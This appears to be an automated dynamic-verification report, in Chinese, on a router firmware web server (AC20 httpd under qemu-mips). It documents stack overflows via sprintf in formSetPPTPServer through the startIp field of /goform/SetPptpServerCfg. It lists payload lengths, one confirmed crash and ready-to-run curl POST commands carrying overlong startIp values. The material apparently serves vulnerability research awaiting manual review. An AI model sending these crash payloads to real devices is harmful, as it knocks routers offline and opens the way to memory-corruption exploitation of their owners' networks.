# 动态验证（待人工复核）

- 目标：`/home/vboxuser/ac20-rootfs-clean-20261231e/bin/httpd`
- 架构 / 运行时：mips / chroot+qemu-mips
- 端口：80
- 对照组：no-crash

> `no-listener` 表示服务没起来，**不是**「没有漏洞」；
> `no-crash` 只表示这一发没打出崩溃，也不等于安全。

## 链 2 · `formSetPPTPServer` → sprintf[fmt]

- 结论：**动态崩溃**
- 源：websGetVar(startIp) · via `v10` · 端点 `SetPptpServerCfg`

| 载荷 | 结果 | 细节 |
|---|---|---|
| `startIp` = `AAAAAAAAAAAAAA…（64B）` | 未崩溃 |  |
| `startIp` = `A.BBBBBBBBBBBB…（200B）` | 崩溃 |  |

```
curl -sS -X POST "http://192.168.0.1:80/goform/SetPptpServerCfg" -H "Host: 192.168.0.1:80" -H "Content-Type: application/x-www-form-urlencoded" -H "Connection: close" --data "startIp=AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA.B.C.D"
```

## 链 3 · `formSetPPTPServer` → sprintf[fmt]

- 结论：**动态未验证**
- 源：websGetVar(startIp) · via `v11` · 端点 `SetPptpServerCfg`

| 载荷 | 结果 | 细节 |
|---|---|---|
| `startIp` = `AAAAAAAAAAAAAA…（64B）` | 环境崩溃·未验证 | pre-request failed before the trigger request |

```
curl -sS -X POST "http://192.168.0.1:80/goform/SetPptpServerCfg" -H "Host: 192.168.0.1:80" -H "Content-Type: application/x-www-form-urlencoded" -H "Connection: close" --data "startIp=AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA.B.C.D"
```

